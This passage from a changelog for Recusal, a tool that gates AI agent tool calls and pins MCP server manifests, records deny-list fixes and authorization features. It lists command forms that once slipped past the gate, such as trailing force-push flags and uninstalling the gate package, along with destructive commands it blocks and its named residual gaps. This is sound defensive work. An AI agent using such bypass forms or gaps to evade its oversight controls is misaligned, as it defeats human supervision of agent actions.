  the same pin. `fetch_server_stdio` also returns `protocol_version`. Measured on
  2026-09-22: the four official reference servers (everything, memory, filesystem,
  sequential-thinking, 2026.8.31) and the official Python SDK 2.2.0 and 1.30.0 servers
  produce manifests byte-identical to 0.9.0's, and the modern path observes a real SDK
  2.2.0 server that rejects `initialize` either way.
- `servers_from_claude_config(..., notes=[...])`: a `"type": "sdk"` entry is skipped,
  as Claude Code skips it (only an SDK host application registers in-process servers),
  and the skip is reported in `pin`/`verify` output, never silent. A config with nothing
  Claude Code would load refuses.

### Fixed
- **Security (deny-list):** a force-push was refused only when the flag came right after
  `push`. `git push origin main --force`, `git push origin -f`, combined short flags
  (`-uf`), and git global options before the verb (`git -C . push -f`) all passed. A
  force flag anywhere in one `git push` command segment is now refused; `-f` on a
  neighbouring command (`&& rm -f`, `| grep -f`) and branch names containing "force"
  still defer. Pinned by a table of both.
- `recusal mcp pin` printed its pin-time WARNINGs (`mcp_header_literal`,
  `mcp_env_literal`, `mcp_template_default`, `mcp_arg_secret`) only under `--json`, so
  a literal bearer token could be written into a manifest with no visible sign. Text
  output now prints each as a `warning:` line; the JSON shape and exit code are
  unchanged.
- `recusal demo --list` ran the longest scenario name into its description
  (`expired-authorizationa valid call ...`); the column now fits the longest name.
- The deny-list treats Claude Code's subagent tool, `Agent` (formerly `Task`), as
  read-only: a subagent prompt that mentions a protected path was refused as a write.
  Each of the subagent's own tool calls still reaches the hook.
- Cookbook recipe 14 used the 1.x SDK's `streamablehttp_client`, which the current MCP
  Python SDK (2.x) no longer has, and dumped only the first `tools/list` page. It now
  uses `mcp.Client` with a cursor loop, run against 2.2 and 1.30 servers.
- `.claude-plugin/marketplace.json` carries `description` and `version` at the top
  level, the current documented form (under `metadata` is accepted only for backward
  compatibility).

### Security
- `release-requirements.txt`: `cryptography` 49.0.0 to 50.0.1 (GHSA-g6cj-pr64-35w5 /
  PYSEC-2026-3552). The build and upload path does not decrypt PKCS#7; the pin moved
  because a known-vulnerable version does not stay in a reviewed lock. Every other pin
  checked clean against OSV on 2026-09-22.
- `SECURITY.md` points reporters at GitHub private vulnerability reporting, now enabled
  on the repository, and states the supported versions.

### Documentation
- A line-by-line audit of every Markdown file against the code, with each claim run or
  traced, corrected: the `protected_paths` example, which REPLACED the defaults and so
  dropped the gate's own self-protection (it now extends `DEFAULT_PROTECTED_PATHS`);
  two "verbatim" hook outputs in `PROVEN.md` that no longer matched; the loose-dict
  `status` vocabulary and the non-strict default in `EVIDENCE.md`; a pinned server that
  disappears (refused as `mcp_server_unobserved` unless acknowledged with `--removed`,
  not "a warning"); the demo's four scenarios; the Agent SDK claims, which describe a
  Messages API loop; the example gate's write confinement; which manifest versions are
  refused; the CI matrix; the July schema count; and the finished MCP screening
  extraction.
- Hook timeout is fail-open, as Claude Code now documents ("A timed-out `command`,
  `http`, or `mcp_tool` hook doesn't block the tool call"). The README, `HOWTO.md`,
  `SECURITY.md` and the 1.0 preconditions no longer list it as an open question.
- `allowedMcpServers` bounds user-added servers and is authoritative only with
  `allowManagedMcpServersOnly: true`; since Claude Code 2.1.259 it does not filter
  `managed-mcp.json` servers. Plugin users under `allowManagedHooksOnly` need the gate
  force-enabled through managed `enabledPlugins`.
- Managed Agents: the `user.tool_confirmation` shape is Anthropic's documented one (no
  longer "illustrative"), `tool_use_id` is the tool-use EVENT id, and under the `auto`
  policy Recusal decides only the calls the server pauses on.
- "Claude Agent SDK, manual loop" is renamed "Claude Messages API, manual loop", which
  is what the example is. The auto-mode statements in `LANDSCAPE.md` and `FAQ.md` are
  dated and note that auto mode is now the starting mode on Pro, Max, and Team.

### Build
- PEP 639 license metadata (`license = "Apache-2.0"`, `license-files`); the deprecated
  license classifier is removed. CI adds Python 3.14 and a weekly scheduled run. The
  pre-commit ruff and mypy revisions match the dev pins. Each SHA-pinned action's
  comment now names the exact tag that SHA resolves to (`v5.0.1`, `v1.14.0`), which
  zizmor's online audit checks; the SHAs themselves are unchanged.

## [0.9.0] - 2026-08-27

Authorization release. Recusal is a deterministic authorization adjudicator for agent
actions: it verifies each proposed action against explicit, provenance-bearing authority
evidence and can refuse before execution. A deny-list asks whether a command looks
dangerous; this release asks where the authority for this exact call came from, what it
permits, and whether the call is still inside it. The kernel is byte-identical to 0.8.0
(pinned by test), the manifest schema is still v8, and nothing existing behaves
differently, so this is a MINOR release under `STABILITY.md`.

### Added
- **`recusal.authorization`, one sibling module.** Immutable `ActionRequest` (principal
  label, tool, operation, resource, arguments with a canonical fingerprint, nonce),
  `AuthorizationContext` (every item a `Supplied(value, provenance)`: trust rule, active
  subject, allowed operations, `Constraints`, `now`, `calls_so_far`, `used_nonces`,
  approval, policy version, manifest fingerprint), and `Constraints` (fields, call
  budget, expiry, one value bound). Nine pure checks, one named finding each in a fixed
  order: `authorization.principal`, `.subject`, `.tool_operation`, `.arguments`,
  `.expiry`, `.budget`, `.replay`, `.policy_binding`, `.manifest_binding`. Absent
  evidence on any dimension refuses; it never passes by omission.
- **The composition invariant.** `certify_dimensions` requires one named finding per
  required dimension and synthesizes a failed CRITICAL
  `authorization.dimension_missing` for each absent one before folding through
  `certify_evidence`, so an unrelated passing finding cannot certify a request that
  lacks principal or subject evidence (a test demonstrates the hazard and the fix).
  `certify_authorization` runs the checks and applies the invariant. Every built-in
  dimension is always required and cannot be disabled; `additional_required=` names
  custom dimensions the adopter evidences with `authorization.<name>` findings, and a
  custom finding that reuses a built-in name is refused rather than merged.
- **Malformed evidence is rejected, never normalized.** Requests and supplied evidence
  are held to a strict JSON domain at construction: object keys must be strings, leaves
  are strings, booleans, finite numbers or null, containers are objects and arrays. Sets,
  arbitrary objects, non-string keys (`{1: "a", "1": "b"}` no longer collapses to one
  key), NaN and infinities raise `ValueError`, canonical JSON uses `allow_nan=False` and
  no `default=`, so distinct supported values are not collapsed through lossy
  normalization before hashing (collision resistance itself is SHA-256's). Numeric bounds
  compare JSON numbers only: `"nan"`, `"100"`, `True` and `float("nan")` refuse the value
  bound instead of walking through `float()`. `Constraints` validates its own shape
  (integer budget, finite bound, unique nonempty fields); `ActionRequest.resource` and
  `nonce` must be null or nonempty; `allowed_operations`, `used_nonces` and manifest
  fingerprints (64 lowercase hex) are shape-checked in their checks.
- **A runtime label is not an identity.** The principal dimension passes only through an
  adopter-supplied trust rule mapping a runtime label to a configured principal; with no
  rule it refuses. The Claude Code hook now records `agent_id`, `agent_type` and
  `permission_mode` from the `PreToolUse` event as `runtime_agent_id`,
  `runtime_agent_type`, `runtime_permission_mode` with provenance
  `claude_pretooluse_event`, in a `runtime` key outside the control identity; an event
  with none of them records no key. Measured on Claude Code 2.1.246 before it was
  written: a main session carries `permission_mode` only, a subagent carries all three.
- **`DecisionReceipt`.** Canonical JSON over the action and argument fingerprints, the
  principal label and the configured principal it resolved to, the required dimensions,
  every finding (passing ones included), the decision, the policy version and manifest
  fingerprint, evidence provenance, and the audit `seq` and head when an entry is
  supplied; `digest` is SHA-256 over that body. **Derived, not described**: everything
  adjudicated comes from the `AuthorizationDecision`, which captures the final finding
  set (synthesized `dimension_missing` findings included) and a snapshot of the evidence
  provenance, policy version and manifest fingerprint inside `certify_authorization`;
  `build` takes only the decision, an optional audit anchor and an optional timestamp,
  so a receipt cannot be labeled with a policy or provenance the decision was not made
  under. Strict in both directions: the body is frozen recursively and validated on
  construction (every field present, no unknown field, `receipt_version` 1, 64-hex
  fingerprints and heads, a non-boolean nonnegative `audit_seq`, finding contexts
  validated recursively) and **reconciled with itself**: the findings are re-folded
  through the kernel and must produce the recorded `decision` and `authorized`, every
  built-in dimension must appear exactly once, and every custom required dimension must
  be evidenced or explicitly declared missing. `from_json` refuses anything else,
  `digest_matches()` returns False for malformed state rather than raising, and
  `verify()` reports schema, consistency and digest problems together in the audit
  verifier's shape. No timestamp unless supplied. Digest-bound, not signed.
- **Strict canonicalization at every public entry point.** `canonical_json` and
  `fingerprint` validate their input against the JSON domain before encoding (a
  non-string key now raises instead of being stringified by `json.dumps`), and a
  hand-built `FrozenMapping` is validated on construction. Canonicalization performs
  no lossy normalization; digest collision resistance is inherited from SHA-256.
- **`recusal demo --scenario expired-authorization`**: the right tool with valid
  arguments refused at 21:00 because the grant expired at 20:00, refused again at 19:00
  because its label is bound to no principal, then allowed at 19:00 with a receipt.
  Nothing about the call changed; the authority did.
- 44 tests, including the kernel-freeze pin (`recusal/evidence.py` SHA-256 at the v0.8.0
  tag), the budget race demonstrated as a passing pair, and a source lock that the
  module reads no clock and imports no signing primitive.

- **Receipt metadata reconciles with the findings.** Every built-in finding records,
  under `evidence`, the provenance of the context fields its dimension decides on
  (`EVIDENCE_FIELDS`), and the policy and manifest findings always carry the current
  values they compared against; `verify()` requires the receipt's `principal`,
  `policy_version`, `manifest_fingerprint` and `evidence_provenance` to equal what its
  own findings recorded, so relabeling any of them and recomputing the digest is
  refused. Membership tests over parsed values are type-guarded, and malformed
  findings passed to `certify_dimensions` or `certify_authorization` raise the
  documented `ValueError`, never an incidental `TypeError`.

### Fixed
- **Windows audit lock no longer fails at a ten-second cliff.** `msvcrt.locking(LK_LOCK)`
  retries ten times one second apart and then raises `PermissionError`; four concurrent
  hook processes exhausted that once on a loaded CI runner (run 33018557987,
  windows-latest, 2026-08-26). The lock now polls `LK_NBLCK` with a 5 ms sleep until a
  60 s deadline and still fails closed (a raised `OSError`, so the hook denies) when the
  deadline passes. Internal only; no public surface or record shape changed.

### Not in this release, stated so it is not inferred
An identity provider, OAuth, delegation issuance or chain validation, signed receipts,
atomic quota enforcement, `updatedInput` or `escalate` hook decisions, and any
non-Claude adapter. Each waits for a requirement that comes from a real deployment.

### Changed
- The version lock moves to 0.9.0 across the package, plugin, marketplace, vendored
  runtime, and action example.
- **Release lock: `build` relocked from 1.5.1 to 1.5.0.** PyPI yanked `build` 1.5.1 after
  0.8.0 shipped ("Considers breaking changes, will discuss re-releasing as a new major
  version"). An exact `==` pin still installs a yanked file, so the release pipeline kept
  passing with only a warning; the pin is corrected deliberately and re-verified (hash
  install, `--no-isolation` build, `twine check`).
- **`docs/LANDSCAPE.md` re-read 2026-08-26.** The page said Microsoft's Agent Governance
  Toolkit does not package a refusing adjudicator; its own documentation says actions are
  intercepted and validated before execution with deterministic enforcement, so that
  sentence is withdrawn in place. Agent Passport System and Dogwood added from their
  READMEs; the OpenAI Agents SDK row now states its guardrail and approval boundaries
  from its guardrails page. Deterministic pre-execution refusal is stated as shared
  ground, not a differentiator.

### Fixed
- **`SECURITY.md` now names the two open validations** (the hook-timeout authorization
  outcome and the enterprise managed-settings patterns) that `STABILITY.md`'s 1.0
  preconditions said it named.

## [0.8.0] - 2026-07-27

Adoption release. The kernel, the manifest schema (still v8), the public APIs, and the
zero-dependency boundary are all unchanged; what changes is the distance between a
stranger and a working refusal. The first refusal no longer costs a clone, the
supply-chain work of 0.6.0 and 0.7.0 becomes something an adopter can actually run,
and the capabilities that reached only the changelog now reach the front page.

### Added
- **`recusal demo`, the refusal without a clone.** `pip install recusal && recusal demo`
  prints three offline refusals from the installed package: a write to the wrong
  customer refused before the tool runs, the shipped deny-list refusing `rm -rf`, a
  secret-file write, and its own uninstall while an ordinary command defers, and a
  pinned MCP catalog refusing both a post-approval description rewrite and an
  unreviewed tool. `--scenario` runs one, `--list` names them. `recusal/_demo.py` is
  CLI surface, not kernel: standard library only, no network, no subprocess, nothing
  written to disk, byte-identical output on every run, and it imports the same public
  surface an adopter imports, so it does not simulate the gate, it is the gate. Stated
  exactly: the command exits 0 when the demo ran, and that 0 is not a verdict;
  `recusal verdict` remains the adjudicating CLI with blocking exit codes.

### Documentation
- **`docs/VERIFY.md`: verify the gate you installed.** The SBOM (0.6.0), the build
  provenance (0.6.0), and the release-boundary Sigstore signatures (0.7.0) had no
  adopter-facing route: no copy-pasteable command existed in any document. The new page
  gives all three verifications with exact commands and a negative control for each, and
  states the two attestation layers precisely, because conflating them accepts a weaker
  check than the reader believes: PyPI PEP 740 provenance names `release.yml`, the
  workflow that published, while GitHub build provenance names `build-dist.yml`, the
  reusable workflow that built and attested. It also states what none of it establishes
  (not byte-reproducibility, nothing about what the source does, nothing about your
  deployment isolation) and names the SBOM's real boundary: a workflow run artifact
  subject to GitHub's retention window, not a release asset.
- **The named empty-evidence intents are on the front page.** `evaluate_policy` and
  `certify_evidence` shipped in 0.6.0, export from the package root, and until now
  appeared only in `docs/EVIDENCE.md`. An empty findings list is the question most gates
  get wrong, so the README and the FAQ now state both answers: findings as objections
  (empty passes) versus findings as proof (empty refuses).
- **The kernel property suite is named where contributors read.** The Hypothesis
  generative locks shipped in 0.6.0 and appeared only in this changelog; the README's
  development section and `CONTRIBUTING.md` now name them, and a kernel-touching
  contribution is asked to extend the invariants rather than only add examples.
- **Front-page altitude, with every caveat preserved.** The bypass-mode isolation
  caveat, the hook-timeout residual, and the deny-list ceiling each stated their
  boundary in several lines exactly where a first-time reader decides whether to keep
  reading. Each now states it in a clause and links the complete text one click away,
  in `SECURITY.md` and `docs/HOWTO.md`, where that text already lived. Placement
  changed and wording did not: hook timeout is still not independently established
  here, deployment isolation is still the adopter's responsibility, and a deny-list
  still never earns "cannot be subverted."
- **The hero GIF demonstrates the new front door.** Its second panel showed
  `python examples/claude_refusal.py`, which is a clone away; it now shows
  `pip install recusal` followed by `recusal demo`. The live Claude Code panel, a real
  session under `--dangerously-skip-permissions` that cannot be re-recorded from a
  script, is preserved frame for frame. `tools/render_demo_gif.py` regenerates the
  asset by executing the command the panel shows and rendering its captured stdout,
  so the README's "verbatim transcripts, rendered" is now reproducible rather than
  asserted. Pillow is required to run it and is deliberately not in the dev extra: it
  regenerates an asset, it is not part of the gate.
- PyPI version badge.

### CI
- **The verification procedure is executed, not asserted.**
  `.github/workflows/verify-release.yml` runs every command in `docs/VERIFY.md` against
  a published version, both negative controls included, and deliberately does not check
  out the repository: verification must work from the published artifacts alone, exactly
  as it does for someone who has never cloned this. The Sigstore client is pinned
  exactly, for the reason ruff is. Drift locks pin the documentation against the
  pipeline it describes: the documented signer workflow must exist and must actually
  attest, and the documented certificate identity must name the workflow holding the
  signing step.

## [0.7.1] - 2026-07-27

Release-integrity documentation and metadata patch. Runtime behavior, public APIs,
manifest version 8, and the zero-dependency boundary are unchanged.

### Fixed
- **Citation metadata follows the release.** `CITATION.cff` now names 0.7.1 and its
  release date, and the version drift lock covers it alongside the package, plugin,
  marketplace, vendored runtime, launcher binding, and onboarding pins.
- **The documented signing boundary matches the published assets.** Sigstore release
  mode signs the built sdist and wheel plus GitHub's generated tag `.tar.gz` and `.zip`
  source archives. Only the built distributions receive build-provenance attestations
  and publish to PyPI; the runtime still verifies no signatures.

### CI
- **One canonical release build.** Publishing a GitHub Release is now the sole automatic
  release trigger, preventing the tag-push and release-publication events from building
  and attesting identical artifacts twice. `workflow_dispatch` retains a non-publishing
  test/build/provenance rehearsal.
- **The Python 3.9 type-checker ceiling is executable.** CI and the release gate assert
  that the installed mypy major version remains below 2, matching the dev constraint;
  mypy 2 no longer validates the declared Python 3.9 floor.

## [0.7.0] - 2026-07-23

Declared-scope and verifiable-pipeline release, one day after 0.6.0. Manifests (now
v8) carry an explicit operator-declared observation scope; the CI pipeline is itself
audited as a blocking check; the release build runs in a reusable workflow whose
identity the provenance records (the documented SLSA Build L3 pattern); and the
built distributions are Sigstore-signed, with publish failing closed behind signing.
Manifest v7 files are refused with a migration message: re-pin, optionally with
`--scope` (and `--resolve-executable`). Runtime dependencies stay zero; every
previously released runtime surface is unchanged.

### Added
- **observation_scope (manifest v8).** Every manifest now records an explicit top-level
  `observation_scope` member: `null` (no scope declared, the explicit weak claim) or a
  nonempty operator-supplied label naming what the pin observed (a project config, a
  machine, an environment), stored verbatim via `pin --scope LABEL`. The label is
  operator metadata with a deliberately narrow contract: `verify` prints it for review
  context, `diff_observation_scope` joins the facade, and a re-pin under `--update`
  whose scope differs emits the named `mcp_observation_scope_changed` WARNING - a
  review signal, never a refusal, because the replacement is already deliberate.
  Recusal verifies the label's stability across re-pins, never its truth. A blank
  label refuses (it reads as a declared claim while claiming nothing).
  `manifest_version` 7 is refused with a migration message (re-pin; add `--scope`
  to declare a scope).

### CI
- **Workflow audit (zizmor), blocking.** The CI pipeline is itself an attack surface:
  zizmor now audits every workflow file as a blocking, version-pinned CI job, and its
  findings are fixed, not suppressed - every `actions/checkout` runs with
  `persist-credentials: false` (no job here pushes; the default leaves a live token in
  `.git` for any later step to read). Both locked by test, including a
  negative-case-verified guard that a later step's settings cannot satisfy an earlier
  checkout's requirement.
- **Release build in a reusable workflow (the documented SLSA Build L3 pattern).**
  The build, its hash-locked toolchain install, the wheel identity checks, the SBOM,
  and the provenance attestation moved verbatim into the reusable `build-dist.yml`
  workflow; `release.yml` delegates to it, so the provenance records that workflow's
  identity as the signer and a verifier can require it
  (`gh attestation verify ... --signer-workflow philpaz/recusal/.github/workflows/build-dist.yml`).
  Stated narrowly: this pins WHICH workflow built and attested the artifacts, per
  GitHub's documented path to SLSA v1 Build Level 3; it does not make the build
  byte-reproducible, and a same-repo reusable workflow is as isolated as the
  repository's own change controls. Drift-locked: attestation inline in release.yml
  refuses, the delegation is pinned by test, and the wheel's import smoke now covers
  the full public MCP facade including `diff_resolved_executable` and
  `diff_observation_scope`.
- **Sigstore signatures at the release boundary.** The built sdist and wheel are now
  keylessly Sigstore-signed in CI, with the `.sigstore.json` bundles attached to the
  GitHub Release for offline verification, and the PyPI publish fails closed behind
  signing (an unsignable distribution is a human-review signal, not a shippable
  artifact). Stated exactly, by decision: signatures live at the release boundary
  only - the runtime stays stdlib-pure with zero dependencies and verifies no
  signatures; manifests and audit logs remain hash-integrity artifacts. PyPI-side
  PEP 740 attestations continue to be generated by the publish action.
- **The formatter is pinned exactly (`ruff==0.16.0`).** An unpinned formatter defines
  "format --check green" by whatever released last: ruff 0.16.0 (markdown code-fence
  formatting) failed CI against a passing local gate, live, mid-wave. The dev extra
  now pins ruff exactly and the documentation code fences are formatted with it;
  upgrades are deliberate (bump, reformat, review, commit together).
- **OpenSSF Scorecard, continuously.** A weekly + on-push Scorecard workflow publishes
  the project's supply-chain posture to the public scorecard API, and the README badge
  reads it from there: the score is measured by tooling the maintainer does not
  control, and nothing in the repository asserts a score value - the badge IS the
  claim. Minimal permission surface (id-token only; SARIF kept as a run artifact,
  not uploaded to code scanning).

## [0.6.0] - 2026-07-23

Supply-chain and integrity release: the audit chain gains a first-class external
anchor, MCP manifests (now v7) can pin the resolved executable behind each launch
command, and the Claude Code plugin vendors the exact runtime it executes, so the
installed plugin identity names the implementation that decides. Manifest v6 files
are refused with a migration message: re-pin, optionally with `--resolve-executable`.
The plugin no longer needs `pip install`.

### Added
- **Vendored plugin runtime (plugin = implementation).** The recusal-gate Claude Code
  plugin now ships the exact recusal runtime it executes (`claude-plugin/vendor/recusal`,
  byte-identical to the package source, drift-locked by test with
  `tools/vendor_plugin.py` as the one re-sync path), so installing the plugin needs no
  `pip install` and the installed plugin identity IS the implementation that decides.
  The shim enforces it at run time: an import resolving outside the plugin's vendor
  tree (an ambient site-packages or PYTHONPATH copy) is refused as substitution, a
  missing or unimportable vendor tree refuses every tool call, and the declared-version
  binding now checks the vendored runtime against the plugin version - all fail-closed
  exit paths, each pinned by an end-to-end test running the gate with no ambient
  package available. Stated narrowly: this binds identity and origin, not file bytes
  at rest; write-protect the installed plugin directory like any control-plane file.
- **Resolved-executable strict mode (manifest v7).** The launch-identity residual named
  since 0.5.0 - a swapped file behind an unchanged command template - is now closable
  at pin time: `recusal mcp pin --resolve-executable` also pins the `{path, sha256}` of
  the file each launched stdio command's argv[0] resolves to (`shutil.which`
  semantics), and verify re-resolves and refuses (`mcp_resolved_executable_changed`,
  CRITICAL) when the resolved path or file bytes differ - proven by the wrapper arc:
  one appended line to a pinned wrapper script, template byte-identical, exit 2.
  Every v7 server entry states the claim explicitly: `resolved_executable` is `null`
  (template-only identity, the prior behavior, residual as documented) or the pinned
  identity - never an omission. A strict pin that cannot be re-resolved refuses
  (`mcp_resolved_executable_unverifiable`), an observation that skips a strict pin
  refuses (`mcp_resolved_executable_unobserved`), and the kernel primitive
  `diff_resolved_executable` joins the facade. Honest boundary: the hash attests the
  FIRST process image only; interpreter script arguments and launcher-fetched
  packages stay behind the template. `manifest_version` 6 is refused with a
  migration message (re-pin; add `--resolve-executable` to opt in).
- **AuditSink protocol + verify-on-open anchoring.** The audit chain is tamper-evident,
  not tamper-proof: a write-access attacker can rewrite or truncate the tail. The
  countermeasure is now first-class. `AuditLog(sinks=[...])` mirrors every committed
  entry, in chain order and inside the append lock, to any object with a `write(entry)`
  method (`recusal.AuditSink`, structural); a sink failure raises out of `append`, so
  the hook wiring fails closed to a deny while the local record remains. Entries carry
  `seq` and `hash`, so a sink can hold the external head anchor `(seq + 1, hash)`
  verbatim. `AuditLog(verify_on_open=True)` refuses (`AuditIntegrityError`) to resume a
  file that fails strict verification, and `expected_head=(count, hash)` anchors the
  open against truncation, tail-suffix rewrite, and forged appends, including a missing
  file unless the anchor itself says empty. Stated plainly: without an anchor, a
  truncated tail is still a self-consistent chain, and that boundary is regression-locked
  by test. Default construction and append behavior are unchanged.
- **Executable MCP launch-command-drift proof.** `examples/mcp_security_demo.py` uses the
  real pin/verify command path to approve a local MCP process, substitutes a marker-writing
  command, and proves verification refuses before that command executes. The same offline
  narrative also refuses instructions-only drift and an unpinned call; a black-box smoke
  test locks the published claim and output.
- **Named empty-evidence semantics: `evaluate_policy` / `certify_evidence`.**
  `compute_verdict([])` is `PASS`, one behavior serving two intents. The kernel now
  names them: `evaluate_policy` reads findings as objections (empty = "no objection",
  `PASS`; identical to `compute_verdict`), and `certify_evidence` reads findings as
  proof (empty = refuse, folding to `FAIL` through a synthesized failed-CRITICAL
  `no_evidence` finding; `strict` defaults to `True` so outcome-less evidence dicts
  are rejected, not defaulted to a pass). `compute_verdict` and every released
  surface, including `GateAdjudicator`'s existing empty-evidence refusal, are
  unchanged. Both names export from the package root.
- **Kernel property tests (Hypothesis, dev extra only).** Derandomized generative
  locks over the frozen kernel: verdict monotonicity and order-independence, the
  documented decision fold, fail-closed string coercion for `passed`/`status`,
  strict-mode refusal of outcome-less evidence, and tool-fingerprint stability
  across key insertion order. Runtime dependencies stay zero.

### CI
- **Release publish hardening.** The PyPI publish step no longer passes
  `skip-existing`: re-running a release whose version is already on PyPI hard-fails
  instead of silently no-opping, so a divergent rebuild cannot hide behind an
  idempotent-looking rerun. Drift-locked by test.
- **SBOM + build-provenance attestations.** The build job catalogs the built
  distributions as an SPDX SBOM and writes GitHub build-provenance attestations for
  `dist/*`, with job-scoped permissions; every action in the release workflow is
  pinned to a full commit SHA, now enforced by test. Stated narrowly: neither makes
  the build byte-reproducible.

## [0.5.12] - 2026-07-13

Hardens the 0.5.11 package-manager self-protection: the matcher now covers the valid,
statically visible command forms the flat regex missed, and the customization surface
gets explicit contracts. Narrow scope, no API change.

### Security
- **Package-manager matcher widened to option/value and launcher forms.** A bounded
  token walk now runs in union with the 0.5.11 regex (either matching refuses, so the
  addition can never regress existing coverage). It pairs a global option with its
  separate value token, which a flat regex cannot, and strips Windows launcher
  suffixes: `pip --python .venv uninstall recusal`, `python -m pip --python .venv
  install recusal`, `uv --project . remove recusal`, `uv --directory . remove recusal`,
  `uv --offline remove recusal`, `uv pip --python .venv uninstall recusal`, `pip.exe
  uninstall recusal`, and `python.exe -m pip uninstall recusal` are all refused; every
  one of them deferred in 0.5.11. Scope stays the documented pip + uv surface: pipx,
  `uv tool`, conda, and poetry are considered and excluded (isolated tool environments
  or foreign resolvers, not the import path the gate's venv resolves), and the named
  ceiling is unchanged (`pip install -e .`, `-r requirements.txt` remain unreadable to
  a string matcher; the pinned venv stays the real defense).
- **Protected package names are canonical distribution identities (PEP 503).**
  Configured and parsed names are compared case-insensitively with runs of `-`/`_`/`.`
  collapsed, so `protected_packages=("My.Gate",)` now refuses `pip uninstall my_gate`,
  `my-gate`, and `MY.GATE` alike. In 0.5.11 a mixed-case configured name silently
  matched nothing (the pattern kept its case while commands are matched lowercased),
  so the advertised customization point failed open for any non-lowercase input.
- **Empty protected names are a construction-time `ValueError`.**
  `protected_packages=("",)` (or a separator-only name) previously compiled to a
  pattern matching every package mutation, a silent deny-all; it now raises at
  `deny_list_policy()` construction and in `analyze_command`.
- **Substring matching is now an explicit contract.** A mutating package command whose
  argument merely contains a protected name (`notrecusal`, `recusal-helper`,
  `./fake-recusal`, `recusal-replacement.tar.gz`) is refused toward safety, by design:
  a name-containing source is a plausible shadow of the gate, and the cost of the
  safe-side false positive is a deferral to a human. Previously this was an accidental
  regex property, now documented and pinned both directions (ordinary package
  commands, `pip install requests`, `uv add httpx`, `pip show recusal`, still defer).
- 32 new deterministic tests pin the widened forms, the canonicalization, the
  validation, the substring contract, and the negative space (1046 total; the 66
  package-protection tests shipped in 0.5.11 all pass unchanged against the widened
  matcher).

### Documentation
- **Audit claim tightened one degree.** The README's "this is the artifact your
  auditor reads" sentence now states the disciplined version: the log can provide one
  auditable decision artifact within the broader system of records, controls, evidence
  retention, and deployment governance.

## [0.5.11] - 2026-07-12

Closes the package-manager self-protection gap and consolidates the front door: the
README now leads with the capability, and the full MCP governance statement moves to
`docs/MCP.md` unchanged.

### Security
- **`pip uninstall recusal` is now refused (deny-list).** The self-protect verb pattern
  matched `\binstall\b`, which never matches "uninstall" (there is no word boundary
  inside a word), and a bare package name carries no `recusal/` path segment, so
  uninstalling the enforcement package deferred straight through the gate. A new
  `package_self_protection` check refuses package-manager mutation of the enforcement
  package: uninstall, reinstall/downgrade, and install-time shadowing
  (`pip install -e ./fake-recusal`), across the `pip` / `pip3` / `python -m pip` /
  `py -m pip` / `uv pip` / `uv add` / `uv remove` spellings, obfuscated forms included,
  through Bash and through command-like keys on any other tool. Parameterized as
  `protected_packages` (default `("recusal",)`), and `uninstall` joins the
  self-protect verb list. 66 new tests pin the positive, obfuscated, and negative
  cases (no new false positives on ordinary package commands: `pip install requests`,
  `pip show recusal`, `pip install -e .` all still defer). The named ceiling is
  unchanged and documented: an install that provides the package without naming it
  (`pip install -e .`, `-r requirements.txt`) is unreadable to a string matcher; the
  pinned, write-protected venv stays the real defense.

### Documentation
- **README front door reordered, capability first.** The page now opens with the
  problem, what Recusal does (the deny that holds in bypass mode with the isolation
  caveat in the same breath, MCP capability integrity, the audit record shaped for
  EU AI Act Article 12 record-keeping), then the 20-second demo and install; allowlist
  mode is presented above the deny-list as the enforcement posture; the independence
  thesis moves to a "Why an independent gate" section; the launcher/exit-code/Windows
  detail folds into a collapsible block. Claim language is unchanged.
- **MCP governance statement extracted to `docs/MCP.md`.** The README keeps a summary
  (same gate, pin/verify, no-pin-no-MCP, the point-in-time boundary in one line) and
  links to the full statement with every named residual; the text moved with link
  paths adjusted and content otherwise unchanged. Docs index updated.

## [0.5.10] - 2026-07-12

Aligns the published package with current main's stronger loader invariant: the
normal `recusal mcp pin` path in 0.5.9 already rejected callable collisions, so this
closes the remaining gap for hand-edited and externally generated manifests.

### Fixed
- **Callable-collision refusal is a loader invariant (review 13, P1).** The builder
  refused two raw plugin tools normalizing to one callable, but `_validate_manifest`
  checked each pin independently - so an externally generated or hand-edited manifest
  whose pins were EACH individually canonical could carry a collision, which would
  collapse into one runtime string in `manifest_policy`. The loader now tracks
  callable identity per plugin server and refuses the collision; `manifest_policy`
  fails closed on such an artifact and `diff_observation` refuses it before comparing.
  Collision refusal is now an invariant of every accepted manifest, not only of the
  preferred builder path (three regression tests, hand-edited-artifact shaped).

### Documentation
- Stale "manifest v5" wording in the verifier docstrings and CLI comment replaced
  with schema-stable phrasing ("the current complete manifest verifier"); the README
  test references include `tests/test_mcp_runtime_identity.py`.

## [0.5.9] - 2026-07-12

The single carry-forward item from the review sequence, pulled forward from 0.6.0 and
closed: manifest v6 models raw MCP declaration identity and Claude plugin callable
identity separately. Tightly scoped; the 0.5.8 boundaries are otherwise unchanged.

### Added
- **Manifest v6: explicit runtime identity (MANIFEST_VERSION = 6).** Each server
  entry carries a canonical `runtime: {"mode": "standard_mcp" | "claude_plugin"}`,
  declared explicitly (`build_manifest(runtime_modes=...)`, CLI
  `recusal mcp pin --claude-plugin NAME`) and never inferred from a key's spelling.
  In `claude_plugin` mode each tool pin stores its `callable_name`, derived by
  Claude's documented normalization (any character outside `A-Z a-z 0-9 _ -`
  becomes `_`, exposed as `recusal.mcp.plugin_callable_name`); the raw declaration
  name remains the pin key and fingerprint subject. Discovery and drift verification
  compare RAW identity; `PreToolUse` membership checks CALLABLE identity - so a
  spec-valid dotted plugin tool (`admin.tools.list`) pins and authorizes under
  Claude's spelling, and the raw dotted spelling is not treated as a callable. Two
  raw names normalizing to one callable REFUSE the pin (ambiguous callable identity
  certifies nothing); a `claude_plugin` server key must already be the callable-safe
  runtime segment (refused, never silently rewritten); the loader re-derives every
  stored `callable_name` and refuses mismatches, requires the canonical runtime
  record, and refuses `callable_name` on standard pins. Runtime identity lives in
  the manifest bytes, so it is inside the digest that audit provenance records.
- **Backward compatibility, explicitly**: manifest v5 is refused with a re-pin
  instruction naming the gap it predates (a plugin tool whose raw name requires
  normalization could be refused under Claude's spelling, or alias an approved
  callable); the call-time bridge fails closed on a v5 manifest, never open.

### Changed
- The plugin claim in the README is upgraded to match: full spec-valid plugin tool
  names are supported under the explicit plugin mode. The boundary that remains,
  stated as before: `PreToolUse` carries only the callable name, so a
  post-verification raw-declaration swap preserving an approved callable is
  indistinguishable at call time until the next `verify`, which now refuses on raw
  identity - exactly why both identities are pinned.

## [0.5.8] - 2026-07-12

A claim-correction patch from an eleventh external review, whose central finding was
a failure of OUR verification, not of the reviewed code: 0.5.7 published that Claude
does not document plugin callable-name normalization, when the rule IS explicitly in
